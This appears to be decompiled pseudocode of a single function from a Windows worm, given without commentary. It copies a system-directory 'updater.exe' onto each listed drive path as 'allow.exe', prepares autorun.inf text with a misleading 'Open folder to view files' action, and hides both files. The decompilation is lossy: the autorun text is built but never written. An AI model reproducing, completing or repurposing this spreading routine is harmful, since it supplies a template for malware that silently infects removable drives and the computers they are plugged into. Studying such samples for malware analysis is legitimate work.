extern char g_404000;  // "l1@"

int VM_1()
{
    char v0;  // [bp-0x414]
    char v1;  // [bp-0x314]
    void* v2;  // [bp-0x210]
    char v3;  // [bp-0x20c]
    char v4;  // [bp-0x10c]
    unsigned int v6;  // eax

    GetSystemDirectoryA(&v1, 0x100);
    strcat(&v1, "\\updater.exe");
    for (v2 = 0; *((int *)((char *)&g_404000 + 0x4 * v2)); v2 += 1)
    {
        memset(&v3, NULL, 0x100);
        memset(&v4, NULL, 0x100);
        memset(&v0, NULL, 0x100);
        strcpy(&v3, *((int *)((char *)&g_404000 + 0x4 * v2)));
        strcpy(&v4, *((int *)((char *)&g_404000 + 0x4 * v2)));
        strcat(&v3, "\\allow.exe");
        strcat(&v4, "\\autorun.inf");
        v6 = CopyFileA(&v1, &v3, 0);
        if (v6)
        {
            sprintf(&v0, "[autorun]\r\nopen=allow.exe\r\naction=Open folder to view files\r\n");
            SetFileAttributesA(&v3, 8194);
            SetFileAttributesA(&v4, 8194);
        }
    }
    return 0;
}
